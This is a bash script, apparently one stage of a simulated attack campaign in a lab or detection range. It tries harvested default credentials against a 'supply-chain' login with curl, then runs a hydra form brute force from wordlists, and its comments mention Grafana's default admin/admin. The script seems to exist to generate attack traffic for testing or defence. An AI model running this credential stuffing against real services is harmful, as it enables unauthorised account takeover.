#!/bin/bash
set -uo pipefail
source "$(dirname "$0")/common.sh"

# Stage 5: credential stuffing. Tries the actually-leaked creds first
# (supply-chain's HTML-comment default account, if harvest_credentials.sh
# found it), then falls back to a generic wordlist -- same shape as a
# real credential-stuffing run against a vendor portal and, once pivoted,
# against mgmt-tier Grafana's default admin/admin.
[ -f "$CREDS_FILE" ] && source "$CREDS_FILE"

log "CREDSTUFF" "Starting hydra form brute-force against supply-chain/login"
if [ -n "${SUPPLY_CHAIN_USER:-}" ]; then
  log "CREDSTUFF" "Trying harvested default account ${SUPPLY_CHAIN_USER} first"
  curl -s -o /dev/null -w 'POST /login (harvested creds) -> %{http_code}\n' \
    -X POST "${TARGET_HTTP}/login" \
    --data "username=${SUPPLY_CHAIN_USER}&password=${SUPPLY_CHAIN_PASS}" \
    | tee -a "$LOG_DIR/attacker-campaign.log"
fi
hydra -L /scripts/wordlists/users.txt -P /scripts/wordlists/passwords.txt \
  -o "$LOG_DIR/hydra-http-$(date +%s).txt" \
  "$TARGET_HOST" http-post-form "/login:username=^USER^&password=^PASS^:F=404" \
  2>&1 | tee -a "$LOG_DIR/attacker-campaign.log"
log "CREDSTUFF" "supply-chain credential stuffing complete"
